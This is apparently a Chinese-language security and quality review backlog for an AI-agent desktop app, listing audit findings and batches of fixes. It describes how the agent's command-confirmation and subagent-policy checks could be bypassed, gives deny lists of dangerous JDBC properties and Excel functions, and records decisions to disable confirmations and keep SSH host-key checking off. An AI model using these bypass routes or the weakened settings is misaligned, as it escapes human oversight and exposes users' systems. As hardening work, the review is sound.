# minion 可优化清单（2026-12-26 代码 × DeepSeek Harness 对照审查）

> **审查基线**：`main` 的 `b40f058`（2026-12-26 13:08 +08:00）。
> **审查日期**：2026-12-26。  
> **对照对象**：本机已安装的 DeepSeek Harness Desktop，运行时查询版本 `0.3.0-rc.5`；对照依据是安装包内的个人版/桌面版文档与包源码，不引用外部记忆。  
> **范围**：`src/main`、`src/resource`、`src/test`、`pom.xml`、README 与现行规范；工作区原有的未跟踪 `docs/ui-redesign/` v4 方案稿、`docs/superpowers/specs/2026-12-21-界面优化v4-design.md` 仅视为待实施方案，**不当作当前实现，也未改动**。  
> **产物性质**：只读审查后的建议清单，**没有修改产品源码、没有提交 Git、没有改变任何已跟踪文件**。本文件是新增的未跟踪文档，保留在工作区供排期。  
> **验证**：`mvn -o test` 在 JDK 8u181 / Maven 3.6.3 下实测：127 个测试类、**1458 个测试全部通过**（0 failures / 0 errors / 0 skipped，总耗时约 73 秒）；`target/minion-0.1.0.jar` 实测 36,752,107 字节（约 35.0 MiB）。本文的缺陷结论来自当前源码控制流、既有测试与定向静态核对，不是对生产环境的渗透测试，也没有对真实数据库/SSH 主机/外部 MCP 执行破坏性操作。  
> **重要提醒**：全绿不等于契约正确。本文多项问题已被现有测试“写成预期”（例如缺终止帧仍按成功、越界读会话放行同时免除高危确认、压后超窗仍继续请求），修复时这些测试也要一起改。  

## 2026-12-26 第二次决议与第一批实施状态

**用户决议**

1. 设置页的空间外读、空间外写、确认开关按**全部常开**处理，并从设置页移除；确认白名单选项整项移除，代码据此重写。相关执行安全项在重写后若已无对应实现，则不再作为优化项。
2. 以下条目**不优化**：`C-02`、`C-07`、`C-08`、`C-11`、`C-12`、`C-13`、`C-14`、`D-05`、`D-06`、`D-07`、`D-08`。
3. 其余条目按原优先级顺序开始优化。

**重评结果**

- **不适用/关闭**：`A-01`、`A-02`、`A-03`、`C-01`。原因：确认与白名单功能已停用，`ConfirmGate` 兼容门面恒放行、不再询问 UI；空间外读写固定允许后，工作区不再是安全边界（A-03 的越界读泄漏不再成立）。`C-01` 的确认卡片仍在源码中但无生产调用路径，不触发。
- **按用户要求不优化**：上列 11 项保留原文作为历史分析，不再排期。其余未完成项按原编号顺序保留。
- **本批已完成/部分完成**（均未提交 Git）：

| 条目 | 状态 | 实施摘要 |
|---|---|---|
| 设置/确认重构（A-01/A-02/A-03/C-01 关联） | 已完成 | `SettingsDialog` 仅保留技能目录、发送键与“应用”；`Config` 删除 `confirm.*`、`paths.*.allowOutside` 方法与白名单追加 API；`config.properties`/两份模板/测试默认配置删除旧键；`ConfirmGate` 改成恒放行兼容门面（常量、无询问、无状态）；系统提示固定空间外可读写；旧配置中的键被忽略。旧测试已改成验证新契约，新增 Config 首次生成不含旧键、旧键无效等断言。 |
| `A-06` 原子写降级 | 已完成 | 临时文件名缩短；只有可识别的“路径过长”错误才走原地写，写入前留旧字节快照、失败回滚；其他 IO 错上抛、不再截断旧文件。 |
| `B-01` 截断流 | 已完成 | 记录 `[DONE]`/真实 `finish_reason`；无终止信号 EOF 或有内容但 `length/content_filter` 抛可重试 `MALFORMED_RESPONSE`；保留“畸形帧后有正文主动降级”的既有容错；更新截断工具流测试。 |
| `B-02` 工作空间改名落盘 | 已完成（基础路径） | 改名后同时更新所有既有 `AgentLoop` 的 `SessionStore` 为新 ctx store，并在会话锁内替换；历史运行中并发目录移动仍需后续收紧。 |
| `B-03` 恢复清空 Todo | 已完成 | `TodoList.replace` 先复制入参；新增 `TodoListTest` 覆盖同实例与外部列表后续修改。 |
| `B-04` 草稿隔离 | 已完成（内存版） | `InputView` 增加按 sessionId 的草稿快照（文字、光标、chips、粘贴状态）；`bindSession` 先存旧再恢复新；发送抛异常时回滚草稿；无窗口/异步拒绝/提交中状态与持久化草稿留后续。 |
| `B-06` 注册表并发 | 已完成 | `ToolRegistry` 的 register/get/all/schemas/containsRegistered 统一加锁；新增并发读写回归测试。 |

**下一批起点**：按原编号从 `A-04`（数据库只读边界）、`A-05`（SSH 身份与凭据）、`A-07`、`A-08`、`B-05`、`B-07` 起继续；`C`/`D` 中未排除且仍适用的项仍待排期。

**第一批验证**：`mvn -o test` → 128 个测试类、1441 个测试全部通过（0 failures/errors/skipped）；`mvn -o package -DskipTests` 成功，`target/minion-0.1.0.jar` 为 36,751,554 字节。旧测试中与新权限契约冲突的 9 个断言已改写为验证“旧键无效、永不询问、空间外可读写”，并新增 Todo 自别名、注册表并发读写回归。

**第二批（继续优化）**

| 条目 | 状态 | 实施摘要 |
|---|---|---|
| `A-04` 数据库只读边界 | 已完成（核心边界） | `SqlGuard` 拒绝 `EXPLAIN PLAN`/`EXPLAIN ANALYZE` 与 `SELECT ... INTO <表>`（仍允许 `INTO @变量` 和普通 `EXPLAIN SELECT`）；`DbExecutor.setReadOnly` 失败不再被吞，直接拒绝查询；`DataSourceValidator` 拒绝 `allowLoadLocalInfile`/`autoDeserialize`/`allowMultiQueries`/`allowUrlInLocalInfile`；MySQL 默认模板改用 `useSSL=true`。大字段 CLOB/BLOB 流式限长、PG/MySQL 会话级只读设置仍待下一步。 |
| `A-07` Excel 公式与上限 | 已完成 | `ExcelCellWriter` 从括号/方括号黑名单升级为纯计算函数白名单（拒绝 WEBSERVICE/RTD/HYPERLINK/CALL 及 `_xlfn.` 变体）；`ExcelEditTool` 在任何 Cell 创建前预检 `updates + append` 总单元格数 ≤ `MAX_WRITE_CELLS`，不再能 20000×200 绕过。新增公式白名单回归测试。 |
| `A-08` SFTP 写路径 | 已完成 | `SshExecutor.get` 下载改同目录 `.part` 临时文件，完整成功后原子/替换移动，任何异常清理临时文件并保留旧目标；`SftpGetTool`/`SftpRenameTool` 对已存在本地/远端目标默认拒绝覆盖，描述同步更新。真实 SFTP 断流集成测试未运行（无可用服务器），按代码路径与现有 SSH 单测验证。 |

**仍未实施（下一批起点）**：`A-05`（SSH 主机密钥/凭据保护，需先定 known_hosts/凭据库方案）、`B-05`（工具事件 callId/status 全链路）、`B-07`（MCP epoch/stdio 写线程）、`B-08`～`B-16`、以及 `C-03`～`C-10` 中未排除项和 `D-01`～`D-04`/`D-09`。

**第二批验证**：`mvn -o test` → 1444 个测试全部通过（0 failures/errors/skipped，128 个 suite，约 76 秒）；`mvn -o package -DskipTests` 成功，`target/minion-0.1.0.jar` 为 36,754,997 字节。数据库守卫、公式白名单与连接属性校验的新增测试均通过；SFTP 断流未做真实服务器集成验证。

**后续用户决议（2026-12-26）**：`A-05`（SSH 主机密钥校验与凭据保护）**不实施、不优化、不再排期**。因此 SSH 的 `StrictHostKeyChecking=no` 与凭据明文保存保持现状；后续批次从 `B-05` 开始。

**第三批（继续优化，A-05 跳过）**

| 条目 | 状态 | 实施摘要 |
|---|---|---|
| `B-10` 压缩输入与硬闸 | 已完成 | 压缩批次现在携带每个工具调用的 `name(arguments…)`（单参数截断 2000 字符），压缩后模型不再丢失精确路径/命令；压缩成功后硬闸改用实际生效的压后 `effective` 评估，压后仍 ≥95% 一律停止本轮并显示“未发送”，不再继续发 400 请求。原先断言“压后仍超也继续请求”的主/子代理相关测试已改写为新契约。 |
| `B-15` usage 校准污染 | 已完成 | `Usage` 增加 `estimated` 标记，`Usage.estimate` 置 true；主/子代理只在非估算的真实 usage 上调用 `calibrate`，本地兜底不再把校准系数拉回 1。 |
| `B-16` Markdown 硬换行 | 已完成 | `MarkdownRenderer` 显式处理 flexmark `HardLineBreak`（行尾双空格/反斜杠），spans 与纯文本不再丢换行；流式展平保留硬换行符；新增渲染回归测试。 |

**仍未实施（从 B-05 开始）**：`B-05`（工具事件 callId/status 全链路）、`B-07`（MCP epoch/写线程）、`B-08`～`B-09`、`B-11`～`B-14`、以及 `C-03`～`C-10` 中未排除项、`D-01`～`D-04`/`D-09`。`A-05` 按用户要求不排期。

**第三批验证**：`mvn -o test -q` → 128 个测试类、1445 个测试全部通过（0 failures/errors/skipped）；`mvn -o package -DskipTests` 成功，`target/minion-0.1.0.jar` 为 36,755,381 字节。未提交 Git。

**提交记录**：以上第一至第三批已由用户要求提交为 `73e74bc fix(core,tools,gui): 收敛权限设置并修复首批审查问题`（未包含此前已有的未跟踪 v4 UI 方案文件）。

**第四批（提交后继续）**

| 条目 | 状态 | 实施摘要 |
|---|---|---|
| `B-09` 子代理成败与策略 | 已完成 | `SubAgentLoop.runDetailed()` 返回 `ok/text` 结构，`TaskTool` 只有 DONE 才返回成功，失败/中断/轮数上限/异常均映射 `ToolResult.error`；`SUB_POLICY` 按 `Locale.ROOT` 小写比较，`Task/askuserquestion/Skill` 大小写变体不再绕过禁用。原 `run()` 保留为兼容文本接口。 |
| `B-08` 停止/取消收尾 | 部分完成 | 用户停止一轮后手动 `/compact` 现在会重置本次操作的停止标志，不再立即静默空转；登记前停止竞态与取消后工具未等待仍需专项改造。 |

**仍未实施（下一批起点）**：`B-05`（工具事件 callId/status 全链路）、`B-07`（MCP epoch/写线程）、`B-08` 剩余部分、`B-11`～`B-14`、`C-03`～`C-10` 未排除项、`D-01`～`D-04`/`D-09`。

**第四批验证**：`mvn -o test -q` → 1445 个测试全部通过（0 failures/errors/skipped）；`mvn -o package -DskipTests` 成功，`target/minion-0.1.0.jar` 为 36,757,039 字节。第四批改动（B-09、B-08 部分、清单状态）位于提交 `73e74bc` 之后，尚未单独提交。

**第五批（完成剩余项 · 进行中）**

| 条目 | 状态 | 实施摘要 |
|---|---|---|
| `B-05` 工具事件身份与状态 | 已完成核心链路 | `AgentUi` 增加带 callId 的重载；`ToolCallExecutor/ToolBatch` 传 call.id，`Message.toolOk` 持久化成败；`EventList.Ev` 增加 `callId/toolOk`；`SessionController` 运行与历史重放都携带；`ChatView` 优先按 callId 配对，旧会话无状态显示“历史结果（状态未知）”而非绿勾成功，旧事件仍兼容 LIFO 配对。 |
| `B-11` 空间切换/改名状态 | 已完成 | 当前空间改名时先取消旧会话激活态，`MainWindow.onWorkspaceChanged` 清除页签选中，避免清空后的旧页签保持高亮且无法点开；原有按列表/页签重新激活仍可用。 |
| `B-12` 大文件与路径锁 | 部分完成 | ReadTool 增加 64MB 大小上限（拒绝前不读入堆）与 offset 越界明确错误；PathLocks 在 Windows 下对规范化路径转小写，防同文件大小写别名命中不同锁。按行流式读取与完整短名别名身份仍待后续。 |
| `B-13` 工作空间配置与 CWD | 已完成 | `WorkspaceManager.load` 跳过空名坏项，缺失/空白/非法 workDir 回退到 jarDir；相对 workDir 按 jarDir 解析为绝对路径；`Main`/`SessionManager` 的 `skills.dir` 同样按 jarDir 解析，不再随进程 CWD 漂移。 |
| `B-14` 恢复占位与错误状态 | 已完成 | `SessionManager` 暴露 `isRestoreCompleted()`；`MainWindow` 在恢复期间显示“正在恢复会话…”，恢复失败置“部分会话恢复失败”，恢复完成后才显示真空态。 |
| `B-07` MCP 生命周期与写帧 | 部分完成 | `McpManager` 为每次连接/断开分配 epoch，迟到连接结果不再复活已断开连接；重连改为 `wait/notify` 而非 50ms 忙等；stdio 写帧用同一锁包住 print/write/flush，避免并行 callTool 粘帧。专用异步写线程与管道满超时仍未实现，大阻塞风险保留。 |

**第五批验证**：`mvn -o test -q` → 1445 个测试全部通过（0 failures/errors/skipped）；`mvn -o package -DskipTests` 成功，`target/minion-0.1.0.jar` 为 36,758,941 字节。

**第五批补充**：B-13/B-14/B-07 增量随后完成，相关定向测试通过；`mvn -o test -q` → 1445 个测试全部通过，`mvn -o package -DskipTests` 成功。

**第六批（进行中）**

- **A-04 余项（大字段）**：CLOB 读取限制 1,000,000 字符并标注截断；`Blob`/`byte[]` 改为限量 Base64 文本，不再输出对象哈希或整值进堆。DbExportTest 通过。
- **C-03（部分）**：会话/工作空间列表支持 Enter/Space 激活当前选中项；主题为图标按钮、普通按钮、上传与 chip 关闭补 2px 键盘焦点描边。悬停行操作键盘直达与完整无障碍名称仍待后续。
- **C-03（补充）**：设置/最小化/最大化/关闭、上传/发送、会话重命名/删除等图标按钮补充 `accessibleText` 并与 tooltip 同步；行操作键盘直达仍待后续。
- **D-04（部分）**：`Config.set` 改为唯一临时文件 + 原子替换（失败降级同目录 move），写盘失败回滚内存旧值并清理 tmp，不再截断已有配置；其它 JSON store 的统一原子写和 UI 保存错误反馈仍待后续。
- **D-09（部分）**：修正 `CONVENTIONS.md` 的 `cli` 旧路径/注册位置/okhttp 3.x、`CLAUDE.md` 的 `plugins.shutdown` 与 README 的旧 jar 体积说明；大规模 README 拆分/归档仍未完成。
- **D-09（补充）**：旧 `OPTIMIZATION-BACKLOG.md` 顶部标为历史快照并指向当前清单，README 顶部加入当前清单入口；README 逐条变更日志拆分和 179 篇历史文档归档索引仍待后续。
- **D-09（补充）**：新增 `docs/README.md` 文档导航，集中列出使用说明、架构、规范、当前/历史审查与历史设计计划；大规模历史文档按年份归档仍待后续。
- **实施设计**：为尚未完成的大项新增 [体验余项实施设计](superpowers/specs/2026-12-26-体验余项-implementation-design.md)，明确 C-05 后续状态/归档/撤销、C-09 工作过程分组、C-10 活动抽屉与 D-01 图片资产外置/增量落盘的拆分与验收，避免一次性大改破坏 UI。
- **C-04（部分）**：`AutoScrollPolicy` 增加用户暂停态，向上滚后即使仍在旧两屏容差内也不会被内容增长拉回；vvalue 到 0.999 才恢复跟随，切会话重置；新增回归测试。独立的“回到底部/新内容”可见按钮仍待后续。
- **D-02（部分）**：选图后的 `Files.readAllBytes`/Base64 移到 `filePool` 后台线程，完成后回 FX 并在原会话仍激活、图片数量未超限时才加块，避免 5MB 图片冻结 UI 或把附件塞进切换后的会话草稿。SessionListView 的每 cell 全量拷贝与流式全文测量尚未处理。
- **D-02（补充）**：侧栏摘要改为 `SessionHandle` 级缓存，按消息数量+末条内容长度指纹失效，仅摘要变化/新消息时才拷贝扫描消息列表；流式全文测量仍待后续。
- **D-03（部分）**：`AgentLoop` 缓存稳态 system prompt，`setAllSkills` 时失效；每轮请求不再重复读项目说明/技能列表。工具 schema 缓存与共享 OkHttp/看门狗仍待后续。
- **C-05（部分）**：侧栏新增本地会话搜索框，按标题、会话 id、最近摘要即时过滤，空查询恢复全部；选中项仅在其仍可见时保留。置顶/归档/撤销删除与待处理状态扩展仍待后续。
- **C-05（补充）**：搜索无结果时侧栏显示“无匹配会话”，清空搜索后恢复真实空态提示。
- **C-05（补充）**：会话支持置顶/取消置顶（会话行悬停 ★ 按钮，状态随 `Session.pinned` 落盘，列表稳定排序置顶优先）；归档过滤、撤销删除与待处理状态仍待后续。
- **C-05（补充）**：会话支持归档/取消归档（右键菜单，`Session.archived` 落盘），侧栏默认隐藏归档，新增“显示归档”开关；右键菜单同时集中提供置顶/重命名/删除入口。撤销删除与完整待处理状态仍待后续。
- **C-05（补充）**：记录 `Session.lastActivityAt`（每次用户回合开始更新，随会话落盘），侧栏排序规则改为置顶优先、其次最近活跃时间倒序，旧会话 lastActivityAt=0 保持原相对顺序。删除撤销与未读/失败状态仍未完成。
- **C-05（补充）**：排序补充归档沉底：显示归档时未归档会话始终排在归档会话之前，再按置顶、最近活跃排序。
- **C-05（补充）**：侧栏/页签状态点增加失败（红）与完成未读（蓝）；错误事件置 failed，非当前会话在轮末且未失败时置 unreadDone，激活会话或开始新轮清除；等待回答/运行中仍优先。删除撤销仍未完成。
- **C-05（删除撤销已由用户取消）**：用户明确要求不要做复杂的删除缓冲/撤销条；删除会话保持点击即调用 `deleteSession`、立即清理磁盘与页签的简单语义，不实现 5 秒撤销，不再将该项视为待办。
- **D-01（部分）**：`SessionStore.save` 同步写 `.meta` 轻量列表索引（id/createdAt/preview），`list()` 优先读 meta、旧会话无 meta 仍回退解析完整 JSON；删除同步清理 meta。图片 base64 外置、JSONL 增量与重命名落盘移出 FX 线程仍待后续。
- **D-01（补充）**：会话图片改为内容寻址资产文件（`<sessionId>.assets/<sha256>.<ext>`），JSON 只保存 `asset` 文件名；保存时临时将 base64 替换为 asset 并在 finally 恢复内存数据，加载时按需读回 base64；旧内联格式兼容读，删除会话时递归清理资产目录。JSONL 增量与重命名后台落盘仍待后续。
- **D-01（补充）**：重命名/置顶/归档的整份会话序列化改投递到会话单线程（`persistAsync`），FX 线程只更新内存字段并立即通知标题；已删除会话跳过队列任务，线程池已关闭时回退同步写。JSONL 追加记录/周期快照仍未实现。
- **D-01（补充）**：后台元数据落盘失败仅记 stderr，不回调 UI Listener，避免工作区/测试清理后迟到错误触发；全量回归中曾发现该迟到 AssertionError，修复后 SessionManager/SessionStore 测试无异常输出。
- **C-04（补充）**：底部 Dock 新增“回到底部”按钮，用户上滚暂停后显示，点击恢复跟随并滚到底；重新发消息/切会话时隐藏复位。
- **C-06（部分）**：基础设置页按“输入与技能 / 访问策略（固定开启）”分组，为技能目录、发送键与固定权限补充说明文案和留白；完整七分区信息架构与保存失败窗内反馈仍待后续。
- **D-04（补充）**：workspace.json/model.json/mcp.json/tools.json 四个 JSON store 统一改走 `AtomicFiles.writeBytes`（唯一临时名 + 原子替换 + 失败清理），不再各自使用固定 `.tmp`；UI 保存失败弹窗反馈仍待后续。
- **D-04（收尾）**：`Config.set` 返回写入成败，设置页“应用”失败弹错误提示且保留旧配置；基础配置与四类 JSON store 已统一原子写。

> **当前暂停点**：已完成项均已分批提交；尚余 `C-05` 撤销删除/完整待处理状态、`C-09` 整轮过程折叠、`C-10` 活动抽屉，以及 `D-01` 图片资产外置/增量持久化、`B-07` 异步写线程、`B-08` 取消收尾等大改。按 `CLAUDE.md` 第 6 条，已新增 [体验余项实施设计](superpowers/specs/2026-12-26-体验余项-implementation-design.md)，需要用户确认该设计后再实施，避免与用户正在调整的 v4 UI 方案冲突；期间只做不改变总体结构的小步收尾。

> **2026-12-26 更新**：用户已确认设计并允许继续修改 GUI；旧 v3 原型的删除由用户确认并已提交（`1dec014`）。后续已补充最近活跃排序、归档沉底、图片资产外置。`mvn -o test -q` 当前为 **128 suites / 1446 tests，0 failures/errors/skipped**。设计中的删除撤销与待处理状态、C-09、C-10、JSONL 增量、B-07 异步写线程、B-08 取消收尾仍待实施。

**第七批（C-09 初版）**

- 轮末（STATS 或历史 ANSWER_FINAL）把本轮 ≥2 张工具/思考/子代理过程卡收拢为一行“▸ 工作过程 · N 步（点击展开）”；点击摘要行在原位显示/再次收起这些卡片，卡片内部展开状态保留。
- 最终回答、错误/警告横幅、提问卡、系统统计、用户输入永不隐藏；折叠摘要作为普通 Seg 参与既有 200 段截断/焦点治理，不改变事件游标与持久化协议。
- 受限：暂未提供独立的“标准/全部展开”设置档位；中间主代理文字答复仍保留在主线。ChatView 系列与 SessionController 定向测试通过。
- **C-09（档位补充）**：Config 新增 `ui.processFold`（默认 true）；基础设置页新增“完成后折叠工作过程卡（标准模式）”开关，立即写入配置并切换全局档位；关闭后后续轮次不生成摘要、已有摘要保留，等价于全部展开。中间主代理文字仍保留在主线。

**全量验证（含 C-09 与 C-05 状态点）**：`mvn -o test -q` → **128 suites / 1446 tests，0 failures/errors/skipped**。

**第八批（C-10 初版）**

- `SessionController` 内存记录最近 100 条子代理活动（编号、描述、开始/结束、完成/失败、报告摘要），不写入主消息历史；`onSubAgentStart/Done/Notice` 同步维护。
- 页签栏新增“子代理活动”按钮，打开当前会话的右侧只读浮层，显示最近 10 条活动的运行中/完成/失败状态与耗时；切会话自动收起。定向测试通过。
- 受限：非实时轮询刷新（打开/切换按钮时刷新）、不展示流式日志、无独立逐子代理取消与抽屉收起状态记忆；主线仍保留既有子代理渲染（待第二阶段切换）。
- **C-10（补充）**：活动浮层打开期间由 1 秒 FX Timeline 原地刷新状态与耗时；关闭时不解建定时器但空转跳过。流式日志展开与逐子代理取消仍待后续。
- **C-10（主线收口）**：`ChatView.onEventFx` 对 `subAgentId>0` 的 THINKING/CONTENT/TOOL_RESULT 及非 AskUserQuestion 的 TOOL_CALL 直接忽略；子代理细节只进活动摘要，主线仅保留 SUB_AGENT_START/DONE 摘要及警告/错误/提问。ChatViewAskPinTest 同步改为断言子代理正文/思考不再出现在主线；ChatView 系列、SessionController、SubAgentLoop 定向测试通过。流式日志展开与逐子代理独立取消仍待后续。
- **C-10（日志展开）**：Activity 维护每子代理最近 6000 字符的日志尾部（思考/正文/工具调用与结果/完成报告/失败说明），活动浮层点击任意摘要行即可展开/收起该子代理日志；切换会话收起并清空展开集合。逐子代理独立取消仍后置。

**第九批（B-07 写线程）**

- `MinionStdioTransport` 普通请求/响应统一投递到唯一守护写线程（`mcp-stdio-writer`），有界队列 256，满载/关闭时拒绝并失败未决请求；调用方立即拿 future，管道满时不再阻塞调用线程，由上层 `CALL_TIMEOUT_MS` 超时控制；每帧仍在写线程内整帧原子写出。
- 初始化通知为保留“写完才回调”的既有握手语义，仍由 `notifyExecutor` 走同步直写（`executeDirect`）；`close()` 同步关闭 writer 线程。
- MCP transport/protocol/AjMcpClient/McpManager 定向测试通过；真实大流量管道阻塞压力未做集成测试。

**第十批（B-08 取消窗口）**

- `ToolBatch.runPooled` 在 `inFlight` 锁内登记 future 后再次检查 stopped，若 `interrupt()` 恰好拿到旧快照导致漏取消，则立即 `cancel(true)`，堵住 submit 后/登记前的取消丢失窗口；随后 `Interruptible.await` 将取消解释为 interrupted 并走剩余结果补记。
- 尚未完成：工具忽略中断时工作线程仍可能在 `finally` 清理 `inFlight` 后继续运行、未引入 draining 禁止下一轮；也未在取消后有限等待工具实际退出。ToolBatch/AgentLoop/SubAgentLoop 定向测试通过。
- **B-08（draining 收尾）**：`ToolBatch.Context` 增加 `toolStarted/toolFinished` 钩子，主代理工具任务在线程池 Callable 的 finally 中真实计数；新用户回合开始前最多等待 5 秒让忽略中断的上一轮工具退出，超时则通过 `ui.onError` 明确拒绝本轮（不追加用户消息、不发模型请求），请用户稍后重试。ToolBatch/AgentLoop/SubAgentLoop 定向测试通过；该闸门仅覆盖主代理池，子代理工具不经过此计数。

**全量验证（含后台元数据持久化、活动面板实时刷新、B-08 draining）**：`mvn -o test -q` → **128 suites / 1446 tests，0 failures/errors/skipped，无后台迟到异常**。

**全量验证（含 C-10 子代理主线收口）**：`mvn -o test -q` → **128 suites / 1446 tests，0 failures/errors/skipped**；活动日志展开后再次全量回归同样通过。

**全量验证（含 C-10、B-07 写线程、B-08 取消窗口）**：`mvn -o test -q` → **128 suites / 1446 tests，0 failures/errors/skipped**。

**第十一批（用户确认：按 HTML 预览实现 C-10 停靠面板 + 完成 D-01 JSONL）**

- **C-10（JavaFX 停靠面板）**：新增 `ActivityPane`，把原右上角浮层改为正文右侧 388px 固定停靠列（`HBox(chatHost, activityPane)`），打开时聊天区收窄不遮挡；顶栏按钮显示活动数量、打开态高亮；头部实时统计运行/完成/失败；提供全部/运行中/完成/失败筛选；点击条目展开/收起该子代理最近日志（完成显示最终报告、失败显示失败详情）；每秒 FX Timeline 刷新运行耗时（`mm:ss`）与状态；保留焦点/无障碍文本、切会话自动收起、空态与图例。实现对应 `docs/previews/c10-activity-preview.html` 的右侧活动面板效果（HTML 主线里的分组摘要块仍由既有主线子代理开始/完成摘要行体现，详细日志与实时状态在右侧面板）。
- **D-01（JSONL 增量 + 周期快照）**：`SessionStore.save` 首次/结构变化写 `<id>.json` 原子快照（`Session.persistRevision` 写入修订号）；后续保存只把完整元数据 + 新增消息切片追加到 `<id>.jsonl`，不重写整份快照。消息前缀指纹变化（压缩/替换/缩短）或每 20 条增量自动回退全量快照并清理日志；截断/损坏日志尾部按最后完整记录停止重放；`load` 先读快照再按连续修订重放，图片序列化走资产外置且增量不内联 base64；删除清理 `.jsonl`。新增 7 个 SessionStore 回归（增量追加不改快照、元数据增量、截断尾部、前缀回退快照、周期压缩、增量图片资产、删除清理）。

**全量验证（第十一批后）**：`mvn -o test -q` → **128 suites / 1453 tests，0 failures/errors/skipped**。

---

## 0. 一句话结论

minion 的底子不差：共享 `TurnEngine`、较严密的上下文压缩、低端机渲染优化、完整的工具输入/结果展示、可折叠工具卡和最终回答 Markdown 都有明确的工程积累，1458 个测试是优势。

这次最该优先补的不是“再加新功能”，而是三件事：

1. **把权限/确认从“演示性 denylist”做成真实边界**：当前有权限扩散、首 token 绕过、路径 junction 越界读、SQL 残余写通道、SSH 关闭主机校验、原子写降级毁旧文件等可直接触发的问题；
2. **把会话状态变成“单一所有者”**：草稿跨会话串、工作空间改名后自动落盘写旧目录、恢复清空 Todo、同名工具结果串卡、重启后失败被显示为成功，属于数据可信度问题；
3. **再按 DSH 的用户体验原则做减法与补齐**：每会话草稿、提交被接受前不清空、Stop 永远可达、阅读位置不被流式抢走、状态可见、键盘可达、视觉语义化——这些比照搬 DSH 的插件市场/Goal/复杂 Web 架构更值得做。

### 先处理：12 项 P0

| 顺序 | 条目 | 一句话原因 |
|---|---|---|
| 1 | **A-01 权限状态模型** | 一次越界读的“会话放行”等于同空间所有会话的高危免确认，且等待确认时同空间所有工具都被监视器锁挡住 |
| 2 | **A-02 命令/外部工具确认规则** | 首 token 检测被 `bash -c`/链式命令绕过；Bash 本身不受工作区路径约束；MCP 工具永不确认 |
| 3 | **A-03 文件读取真实路径边界** | 工作区内的 junction/文件符号链接可绕过越界读确认 |
| 4 | **A-04 数据库只读边界** | `EXPLAIN PLAN FOR`、`SELECT INTO`、只读失败被吞、危险 JDBC URL 属性 |
| 5 | **A-05 SSH 身份与凭据** | 连接任意主机都 `StrictHostKeyChecking=no`，密码/口令写明文 `tools.json` |
| 6 | **A-06 原子写降级** | 磁盘满/权限/IO 错误也会直接覆写目标，旧文件先被截断 |
| 7 | **B-01 截断流当成功** | EOF 无 `[DONE]`/`finish_reason` 仍成功；`finish_reason=length` 也能返回可执行工具调用 |
| 8 | **B-02 工作空间改名后的落盘分叉** | 改名后每轮自动保存仍写旧目录，重启从新目录恢复会丢改后的回复 |
| 9 | **B-03 恢复清空 Todo** | 生产恢复对同一个实例做 `clear()` 后 `addAll(self)`，确定性清空 |
| 10 | **B-04 会话草稿串用** | A 的草稿/图片切到 B 后可直接误发给 B；发送失败/被拒时草稿已丢 |
| 11 | **B-05 工具卡身份与状态** | 并行同名调用按“后进先出”配对；历史失败被重演为绿勾成功 |
| 12 | **B-06 MCP 注册竞态** | 连接线程 `LinkedHashMap.put` 与会话线程 `schemas()/get()` 并发，可崩溃/漏工具 |

> 这 12 项里，B-02、B-03、B-04、B-05、B-06、A-06 改动面小，适合先写失败测试后修复；A-01/A-02/A-04 需要先定安全模型，不要只补黑名单。

---

## 1. 现状基线与判断

| 维度 | 当前情况 | 判断 |
|---|---|---|
| 工程/测试 | 185 个主 Java 文件（26,460 行）、135 个测试 Java 文件（23,836 行）；127 个测试类、1458 个测试全绿；fat jar 约 35 MiB | **较强**。但关键问题没有端到端回归，部分测试反而固化了错误行为 |
| 核心执行 | `TurnEngine`/`ModelTurnRunner`/`ToolBatch` 已统一主/子代理；压缩、长重试、输出截断、取消框架成熟 | **中上**。状态机仍有取消窗口、截断完成判断、子代理成功/失败语义等缺口 |
| 安全与权限 | 文件工具路径守卫 + 高危确认卡 + SQL 只读守卫，设计意图清晰 | **弱**。只读守卫、确认、SSH、路径保护存在多个可绕过/扩散；Bash/MCP 没有真实边界 |
| 数据一致性 | 会话 JSON 原子写，UI 事件有上限/合并/缓存 | **需优先补**。工作空间改名、Todo 恢复、草稿、工具卡身份都是可复现缺陷 |
| UI 视觉 | 深色工作台风格统一：窗口/侧栏/内容三级表面，珊瑚强调色，740px 阅读列，状态点、工具卡、Markdown 排版已迭代多轮 | **已有辨识度**。当前主问题不是“丑”，而是主题只有一套硬编码、层级信息挤在设置页、缺少焦点态和可调整性 |
| 操作体验 | 多会话并行、@ 文件补全、输入块、最终回答 Markdown、上下文环、危险确认 | **有亮点但关键闭环不足**：草稿、停止、阅读滚动、搜索/组织、键盘可达性、保存反馈 |
| 文档/发布 | README 49,909 字节、189 个 Markdown 文档（约 3.8 MB）；规范的若干事实已过期；无 CI/wrapper | **需收敛**。文档多但入口过密，旧审查基线会误导维护者 |

### 1.1 已验证的基线事实

- 主代码：185 个 `.java`，按 `Get-Content | Measure-Object -Line` 统计 26,460 行；测试：135 个 `.java`、23,836 行。
- 测试：`mvn -o test` → 127 个 suite、1458 tests、0 failures、0 errors、0 skipped；`BUILD SUCCESS`。
- 产物：`minion-0.1.0.jar` 与 shaded jar 均为 36,752,107 字节（2026-12-26 13:06 生成，审查时未重新打包）。
- README 中 `约 8 MB` 的 fat jar 说明已与当前产物不符；`CONVENTIONS.md` 仍写“界面/命令 → `cli`”“普通工具在 Main 注册”“okhttp 长期选 3.x”，与实际代码/POM 不一致（详见 D-09）。
- 文档下的 179 个 Markdown 文件中，`docs/superpowers/specs` 116 篇、`plans` 60 篇；没有归档索引，历史设计很容易被当作现状。

### 1.2 旧 [OPTIMIZATION-BACKLOG.md](OPTIMIZATION-BACKLOG.md)（2026-10-30，`b25cdbf`）核对

旧文有价值的细节不需要复制；本节只标出当前状态，避免把已修项重新当新问题：

- **确认已修/已收敛**：P0-2（`[DONE]` 立即收尾）、P0-3（SSE 畸形帧容错）、P0-6（文件补全扫描不再锁 FX 线程）、P1-5（合并 FX 投递）、P1-6（事件/视图缓存上限）、P1-8（页签状态点节点复用）、P2-2/P2-3（共享回合引擎、子代理预算/记账）；P0-10（WebFetch 已删）不再适用。
- **部分修复，仍不能勾掉**：P1-3（有校准/硬闸框架，但见 B-10、B-15）；P1-4（流式有增量展平，但每帧仍全量 `setText`/测量）；P1-7（首屏异步已做，后台仍全量恢复）；P1-15（URL 已不拼入工具描述，但数据库边界问题仍在）；P0-8（危害因共享引擎已收敛，`onError` 仍是死回调）；P0-4/P0-5 仅修了会话集合与部分握手线程（见 B-06/B-07）。
